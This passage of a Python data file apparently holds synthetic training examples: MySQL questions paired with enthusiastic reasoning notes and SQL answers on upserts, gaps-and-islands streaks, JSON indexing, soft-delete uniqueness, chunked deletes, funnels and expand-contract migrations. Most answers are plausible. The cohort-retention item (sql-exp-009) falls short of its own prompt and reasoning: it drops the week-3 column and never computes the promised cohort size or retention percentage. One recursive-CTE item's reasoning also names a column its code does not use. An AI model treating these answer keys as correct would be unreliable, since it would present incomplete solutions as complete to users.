        "sql-exp-003",
        "MySQL",
        "feature_engineering",
        ["MySQL-8", "upsert", "ON-DUPLICATE-KEY-UPDATE", "row-alias"],
        False,
        "Write a MySQL 8.0.20+ / 8.4 compliant bulk upsert (`INSERT ... ON DUPLICATE KEY UPDATE`) that avoids the deprecated `VALUES(col)` function and only updates `updated_at` when values actually change.",
        r"""1. MySQL 8.0.20 / 8.4 Deprecation Fix:
- `ON DUPLICATE KEY UPDATE name = VALUES(name)` is **deprecated in MySQL 8.0.20+** and triggers warnings (removed in future versions)!
- Replace with the modern **row alias syntax**: `INSERT INTO ... VALUES (...) AS new ON DUPLICATE KEY UPDATE name = new.name, price_cents = new.price_cents`!
- Comparing `products.name <> new.name` (or `<=>` NULL-safe equality when columns are nullable!) prevents unnecessary row writes and binlog bloat when re-importing unchanged rows.""",
        r"""```sql
INSERT INTO products (sku, name, price_cents)
VALUES
  ('KB-01', 'Mechanical Keyboard', 12900),
  ('MS-02', 'Wireless Mouse', 6900)
AS new
ON DUPLICATE KEY UPDATE
  name = new.name,
  price_cents = new.price_cents,
  updated_at = IF(
    products.name <> new.name OR products.price_cents <> new.price_cents,
    CURRENT_TIMESTAMP(6),
    products.updated_at
  );
```""",
    ),
    (
        "sql-exp-004",
        "MySQL",
        "feature_engineering",
        ["MySQL-8", "gaps-and-islands", "streaks", "window-functions"],
        False,
        "Write a MySQL 8 Gaps-and-Islands query to find each user's longest consecutive daily login streak from a `user_logins(user_id, login_date)` table that may contain multiple logins per day.",
        r"""1. Gaps-and-Islands Mathematical Trick:
- First deduplicate to distinct `(user_id, login_day)` rows!
- Subtract `ROW_NUMBER() OVER (PARTITION BY user_id ORDER BY login_day)` days from `login_day`: **`DATE_SUB(login_day, INTERVAL rn DAY)`** produces the EXACT same anchor date for every day in a consecutive streak, and jumps forward on any gap!
- Group by `(user_id, island_key)` to get every streak length, then take `MAX(streak_days)` per user!""",
        r"""```sql
WITH distinct_days AS (
  SELECT DISTINCT user_id, DATE(logged_in_at) AS login_day
  FROM user_logins
),
islands AS (
  SELECT
    user_id,
    login_day,
    DATE_SUB(
      login_day,
      INTERVAL ROW_NUMBER() OVER (PARTITION BY user_id ORDER BY login_day) DAY
    ) AS island_key
  FROM distinct_days
),
streaks AS (
  SELECT
    user_id,
    MIN(login_day) AS streak_start,
    MAX(login_day) AS streak_end,
    COUNT(*) AS streak_days
  FROM islands
  GROUP BY user_id, island_key
)
SELECT
  user_id,
  MAX(streak_days) AS longest_streak_days
FROM streaks
GROUP BY user_id;
```""",
    ),
    (
        "sql-exp-005",
        "MySQL",
        "optimization",
        ["MySQL-8", "JSON", "generated-column", "secondary-index"],
        False,
        "How do you index a hot field `$.event_type` inside a MySQL 8 `JSON` column so queries like `WHERE payload->>'$.event_type' = 'payment.failed'` use a B+Tree index instead of a full table scan?",
        r"""1. Indexing JSON in MySQL 8:
- MySQL cannot place a regular B+Tree index directly on a raw `JSON` column!
- Add a **`VIRTUAL` generated column** (`event_type VARCHAR(64) GENERATED ALWAYS AS (payload->>'$.event_type') VIRTUAL`) and create a normal (or composite!) index on `(event_type, created_at)` — zero extra row storage overhead for `VIRTUAL`, and MySQL 8's optimizer automatically matches queries using either `event_type` OR `payload->>'$.event_type'`!""",
        r"""```sql
ALTER TABLE webhook_logs
  ADD COLUMN event_type VARCHAR(64)
    GENERATED ALWAYS AS (JSON_UNQUOTE(JSON_EXTRACT(payload, '$.event_type'))) VIRTUAL,
  ADD INDEX idx_webhook_event_created (event_type, created_at DESC);

-- Uses idx_webhook_event_created via index range scan (no full table scan):
SELECT id, created_at, payload
FROM webhook_logs
WHERE event_type = 'payment.failed'
  AND created_at >= UTC_TIMESTAMP() - INTERVAL 24 HOUR
ORDER BY created_at DESC
LIMIT 50;
```""",
    ),
    (
        "sql-exp-006",
        "MySQL",
        "architecture",
        ["MySQL-8", "soft-delete", "unique-constraint", "generated-column"],
        False,
        "In MySQL 8, how do you enforce a `UNIQUE` email constraint ONLY among active (non-soft-deleted) users (`deleted_at IS NULL`) so a user can re-register after deleting their account?",
        r"""1. Why `UNIQUE(email, deleted_at)` Fails in MySQL:
- In SQL, `NULL != NULL` in unique indexes — so `UNIQUE(email, deleted_at)` allows **UNLIMITED duplicate active users** with `('a@b.com', NULL)`!
- **Clean MySQL 8 Solution**: Add a `VIRTUAL` generated column `active_flag TINYINT GENERATED ALWAYS AS (IF(deleted_at IS NULL, 1, NULL)) VIRTUAL` and put **`UNIQUE KEY uq_active_email (email, active_flag)`**!
  - Active rows have `(email, 1)` -> strictly unique!
  - Soft-deleted rows have `(email, NULL)` -> multiple historical deleted rows allowed cleanly!""",
        r"""```sql
CREATE TABLE users (
  id          BIGINT UNSIGNED NOT NULL AUTO_INCREMENT,
  email       VARCHAR(255) NOT NULL,
  deleted_at  DATETIME(6) NULL DEFAULT NULL,
  active_flag TINYINT GENERATED ALWAYS AS (IF(deleted_at IS NULL, 1, NULL)) VIRTUAL,
  PRIMARY KEY (id),
  UNIQUE KEY uq_users_active_email (email, active_flag)
) ENGINE=InnoDB
  DEFAULT CHARSET=utf8mb4
  COLLATE=utf8mb4_0900_ai_ci;
```

Active users collide on `(email, 1)` while any number of soft-deleted historical rows (`deleted_at IS NOT NULL`) evaluate to `(email, NULL)` and never conflict.""",
    ),
    (
        "sql-exp-007",
        "MySQL",
        "optimization",
        ["MySQL-8", "batch-delete", "locking", "InnoDB"],
        False,
        "Write a safe chunked archival/deletion pattern in MySQL 8 to purge 50 million expired rows from `audit_events` without stalling production traffic, blowing up the InnoDB undo log, or causing replication lag.",
        r"""1. Why `DELETE FROM audit_events WHERE created_at < ...` Crashes Production:
- Locking 50M rows in ONE transaction holds massive gap/record locks, bloats the InnoDB undo tablespace, and stalls replicas for minutes!
- Delete in small primary-key-ordered batches (`LIMIT 5000`) inside a loop (committing after each batch and sleeping 50–100ms between batches), using an index on `(created_at, id)`!""",
        r"""```sql
-- Execute repeatedly from a CLI script until ROW_COUNT() = 0, pausing 50-100ms between chunks:
DELETE FROM audit_events
WHERE created_at < UTC_TIMESTAMP() - INTERVAL 90 DAY
ORDER BY id ASC
LIMIT 5000;
```

With an index on `(created_at, id)`, each chunk commits in milliseconds, bounds InnoDB undo-log growth, and keeps replica lag near zero.""",
    ),
    (
        "sql-exp-008",
        "MySQL",
        "feature_engineering",
        ["MySQL-8", "deduplication", "CTE", "ROW_NUMBER"],
        False,
        "Write a MySQL 8 query to safely remove duplicate `(email)` rows from a legacy `subscribers` table while keeping the single most recently updated row (`updated_at DESC, id DESC`).",
        r"""1. Safe MySQL 8 Deduplication Pattern:
- Preview duplicates first with a `SELECT` CTE before running `DELETE`!
- Rank every duplicate group using `ROW_NUMBER() OVER (PARTITION BY email ORDER BY updated_at DESC, id DESC) AS rn` and delete via `JOIN` on primary key `id` where `rn > 1` (MySQL allows multi-table `DELETE s FROM subscribers s JOIN (...) d ON s.id = d.id`)!
- Follow up immediately by adding `UNIQUE KEY uq_subscribers_email (email)` so duplicates can never recur!""",
        r"""```sql
DELETE s
FROM subscribers AS s
JOIN (
  SELECT
    id,
    ROW_NUMBER() OVER (
      PARTITION BY email
      ORDER BY updated_at DESC, id DESC
    ) AS rn
  FROM subscribers
) AS ranked
  ON ranked.id = s.id
WHERE ranked.rn > 1;
```

After deduplicating inside a maintenance window, immediately enforce `ALTER TABLE subscribers ADD UNIQUE KEY uq_subscribers_email (email);` so duplicate emails can never enter the table again.""",
    ),
    (
        "sql-exp-009",
        "MySQL",
        "feature_engineering",
        ["MySQL-8", "cohort-retention", "analytics", "CTE"],
        False,
        "Write a clean MySQL 8 weekly cohort retention query showing signup cohort week, cohort size, and active returning users at weeks `0, 1, 2, 3, 4`.",
        r"""1. Cohort Retention SQL Structure:
- Normalize signup and activity timestamps to Monday week starts (`DATE_SUB(DATE(ts), INTERVAL WEEKDAY(ts) DAY)`).
- Compute `week_offset = TIMESTAMPDIFF(WEEK, cohort_week, activity_week)` filtering `week_offset BETWEEN 0 AND 4`.
- Count `DISTINCT user_id` per `(cohort_week, week_offset)` and compute retention percentage cleanly with `NULLIF(cohort_size, 0)`!""",
        r"""```sql
WITH user_cohorts AS (
  SELECT
    id AS user_id,
    DATE_SUB(DATE(created_at), INTERVAL WEEKDAY(created_at) DAY) AS cohort_week
  FROM users
),
activity AS (
  SELECT DISTINCT
    e.user_id,
    c.cohort_week,
    TIMESTAMPDIFF(
      WEEK,
      c.cohort_week,
      DATE_SUB(DATE(e.occurred_at), INTERVAL WEEKDAY(e.occurred_at) DAY)
    ) AS week_offset
  FROM events AS e
  JOIN user_cohorts AS c ON c.user_id = e.user_id
)
SELECT
  cohort_week,
  COUNT(DISTINCT CASE WHEN week_offset = 0 THEN user_id END) AS w0_users,
  COUNT(DISTINCT CASE WHEN week_offset = 1 THEN user_id END) AS w1_users,
  COUNT(DISTINCT CASE WHEN week_offset = 2 THEN user_id END) AS w2_users,
  COUNT(DISTINCT CASE WHEN week_offset = 4 THEN user_id END) AS w4_users
FROM activity
WHERE week_offset BETWEEN 0 AND 4
GROUP BY cohort_week
ORDER BY cohort_week DESC;
```""",
    ),
    (
        "sql-exp-010",
        "MySQL",
        "feature_engineering",
        ["MySQL-8", "FULLTEXT", "search", "BOOLEAN-MODE"],
        False,
        "Explain when MySQL 8 `FULLTEXT` search beats `LIKE '%term%'`, create a `FULLTEXT` index on `articles(title, body)`, and write a parameterized relevance-ranked `MATCH ... AGAINST (... IN BOOLEAN MODE)` query.",
        r"""1. Why `LIKE '%term%'` Cannot Use B+Tree Indexes:
- Leading `%` forces a full table scan (`O(N)` rows)!
- InnoDB `FULLTEXT` creates an inverted word index supporting fast multi-word relevance ranking!
- Always sanitize user input before passing to `IN BOOLEAN MODE` (strip boolean operators `+ - @ < > ( ) ~ * "` unless intentionally supported) so malformed syntax never throws `ERROR 1064`!""",
        r"""```sql
ALTER TABLE articles
  ADD FULLTEXT INDEX ft_articles_title_body (title, body);

-- Parameterized relevance-ranked search (sanitize boolean operators in app layer first):
SELECT
  id,
  title,
  MATCH(title, body) AGAINST (? IN NATURAL LANGUAGE MODE) AS relevance
FROM articles
WHERE MATCH(title, body) AGAINST (? IN NATURAL LANGUAGE MODE)
ORDER BY relevance DESC, id DESC
LIMIT 20;
```""",
    ),
    (
        "sql-exp-011",
        "MySQL",
        "feature_engineering",
        ["MySQL-8", "booking-overlap", "intervals", "FOR-UPDATE"],
        False,
        "Write an overlap-free room booking check in MySQL 8 for half-open `[start_at, end_at)` reservations so back-to-back bookings (`10:00–11:00` and `11:00–12:00`) are allowed while overlapping bookings are blocked atomically.",
        r"""1. Exact Half-Open Interval Overlap Formula:
- Two half-open intervals `[A_start, A_end)` and `[B_start, B_end)` overlap **if and only if**:
  `A_start < B_end AND A_end > B_start`!
- Under concurrency, lock the parent `rooms` row (`SELECT id FROM rooms WHERE id = ? FOR UPDATE`) FIRST inside the transaction so two simultaneous booking requests for the exact same room serialize cleanly without phantom-insert races!""",
        r"""```sql
-- Inside BEGIN ... COMMIT transaction:
-- Step 1: Serialize bookings for this specific room to eliminate phantom-insert races
SELECT id FROM rooms WHERE id = ? FOR UPDATE;

-- Step 2: Check for any overlapping active reservation (half-open [start_at, end_at))
SELECT id
FROM bookings
WHERE room_id = ?
  AND status = 'confirmed'
  AND start_at < ?  -- requested_end
  AND end_at   > ?  -- requested_start
LIMIT 1;
-- If 0 rows returned, INSERT the new booking and COMMIT.
```""",
    ),
    (
        "sql-exp-012",
        "MySQL",
        "feature_engineering",
        ["MySQL-8", "recursive-CTE", "hierarchy", "depth-guard"],
        False,
        "Write a MySQL 8 Recursive CTE to fetch a category breadcrumb path from any leaf category up to the root, including a `depth < 32` guard and cycle detection to prevent infinite loops on corrupted parent links.",
        r"""1. Recursive CTE Safety Guardrails:
- Corrupted cycles (`A -> B -> A`) hit `cte_max_recursion_depth` and error unless guarded!
- Track a comma-delimited `path` string (`FIND_IN_SET(parent_id, path) = 0`) AND `depth < 32` to guarantee termination even on cyclic data!
- Using `FIND_IN_SET(c.id, a.visited) = 0` stops cyclic corruptions immediately rather than crashing the request, and ordering by `depth DESC` returns root-to-leaf order ready for breadcrumb UI rendering.""",
        r"""```sql
WITH RECURSIVE ancestors AS (
  SELECT id, parent_id, name, 0 AS depth, CAST(id AS CHAR(512)) AS visited
  FROM categories
  WHERE id = ?

  UNION ALL

  SELECT c.id, c.parent_id, c.name, a.depth + 1, CONCAT(a.visited, ',', c.id)
  FROM categories AS c
  JOIN ancestors AS a ON c.id = a.parent_id
  WHERE a.depth < 32
    AND FIND_IN_SET(c.id, a.visited) = 0
)
SELECT id, name, depth
FROM ancestors
ORDER BY depth DESC; -- Root first, target leaf last
```""",
    ),
    (
        "sql-exp-013",
        "MySQL",
        "optimization",
        ["MySQL-8", "covering-index", "EXPLAIN", "dashboard"],
        False,
        "Design a single covering composite index in MySQL 8 for a SaaS analytics query filtering by `(tenant_id, status)` and date range `created_at >= ?`, summing `total_cents` without touching the clustered primary key table (`Using index`).",
        r"""1. ESR + Covering Index Principle:
- **E**quality columns first: `(tenant_id, status)`
- **R**ange column next: `created_at`
- **Covering** payload column appended at the end: `total_cents`!
- Because every column referenced in `WHERE` and `SUM(total_cents)` lives inside the secondary B+Tree leaf pages, InnoDB answers the aggregation with **`Extra: Using index`** (zero primary-key random lookups!).""",
        r"""```sql
ALTER TABLE orders
  ADD INDEX idx_orders_tenant_status_created_total (tenant_id, status, created_at, total_cents);

-- Served 100% from the secondary index (EXPLAIN shows Extra: Using index):
SELECT
  COUNT(*) AS paid_orders,
  COALESCE(SUM(total_cents), 0) AS revenue_cents
FROM orders
WHERE tenant_id = ?
  AND status = 'paid'
  AND created_at >= ?;
```""",
    ),
    (
        "sql-exp-014",
        "MySQL",
        "feature_engineering",
        ["MySQL-8", "funnel-analysis", "conditional-aggregation"],
        False,
        "Write a single-pass MySQL 8 conversion funnel query calculating how many unique users completed Step 1 (`page_view`), Step 2 (`signup`), and Step 3 (`purchase`) in chronological order within a 7-day window.",
        r"""1. Single-Pass Ordered Funnel Pattern:
- Compute each user's earliest timestamp for each funnel stage using `MIN(CASE WHEN event_name = ... THEN occurred_at END)`.
- Verify chronological progression (`t_signup >= t_view` AND `t_purchase >= t_signup` AND `t_purchase <= t_view + INTERVAL 7 DAY`) so out-of-order events don't inflate conversion!
- Adding a composite index on `(occurred_at, user_id, event_name)` lets InnoDB cover the 30-day scan efficiently without sorting the entire historical events table.""",
        r"""```sql
WITH per_user AS (
  SELECT
    user_id,
    MIN(CASE WHEN event_name = 'page_view' THEN occurred_at END) AS t_view,
    MIN(CASE WHEN event_name = 'signup'    THEN occurred_at END) AS t_signup,
    MIN(CASE WHEN event_name = 'purchase'  THEN occurred_at END) AS t_purchase
  FROM product_events
  WHERE occurred_at >= UTC_TIMESTAMP() - INTERVAL 30 DAY
  GROUP BY user_id
)
SELECT
  COUNT(CASE WHEN t_view IS NOT NULL THEN 1 END) AS step1_viewed,
  COUNT(CASE WHEN t_view IS NOT NULL AND t_signup >= t_view THEN 1 END) AS step2_signed_up,
  COUNT(
    CASE
      WHEN t_view IS NOT NULL
       AND t_signup >= t_view
       AND t_purchase >= t_signup
       AND t_purchase <= t_view + INTERVAL 7 DAY
      THEN 1
    END
  ) AS step3_purchased
FROM per_user;
```""",
    ),
    (
        "sql-exp-015",
        "MySQL",
        "architecture",
        ["MySQL-8", "zero-downtime-migration", "expand-contract", "ALGORITHM-INSTANT"],
        True,
        "Give the exact zero-downtime Expand-Migrate-Contract SQL playbook in MySQL 8 to rename and backfill a heavily queried `users.full_name` column to `users.display_name` without blocking live reads or writes.",
        r"""1. Why Direct `ALTER TABLE ... RENAME COLUMN` Causes Outages:
- Rolling app deploys have old and new code running simultaneously for several minutes; renaming in-place immediately crashes all running old containers with `Unknown column 'full_name'`!
- **4-Step Expand-Contract Playbook**:
  1. **Expand**: Add nullable `display_name` via `ALGORITHM=INSTANT` (metadata-only, sub-millisecond!).
  2. **Dual-Write**: Deploy app writing BOTH `full_name` and `display_name` (reading `COALESCE(display_name, full_name)`).
  3. **Chunked Backfill**: Backfill historical rows in 5,000-row PK chunks (`WHERE id BETWEEN ... AND display_name IS NULL`).
  4. **Contract**: Deploy app reading/writing only `display_name`, add `NOT NULL` if needed, then drop `full_name` in a later release!""",
        r"""```sql
-- Phase 1 (Expand — instant metadata-only DDL in MySQL 8):
ALTER TABLE users
  ADD COLUMN display_name VARCHAR(120) NULL DEFAULT NULL,
  ALGORITHM=INSTANT;

-- Phase 2: Deploy app dual-writing full_name & display_name, reading COALESCE(display_name, full_name).

-- Phase 3 (Chunked Backfill — repeat per PK range until complete):
UPDATE users
SET display_name = full_name
WHERE id BETWEEN 1 AND 5000
  AND display_name IS NULL;

-- Phase 4 (Contract — ONLY after all app instances stop referencing full_name):
ALTER TABLE users
  DROP COLUMN full_name,
  ALGORITHM=INSTANT;
```""",
    ),
]

EXAMPLES: list[CodingExample] = [
    CodingExample(
        id=eid,
        domain=domain,
        task_type=ttype,
        difficulty="master",
        thinking_style="medium",
        subtopics=subtopics,
        eval_split=is_eval,
        user_prompt=prompt,
        thinking=thinking,
        answer=answer,
    )
    for eid, domain, ttype, subtopics, is_eval, prompt, thinking, answer in _SPECS
]
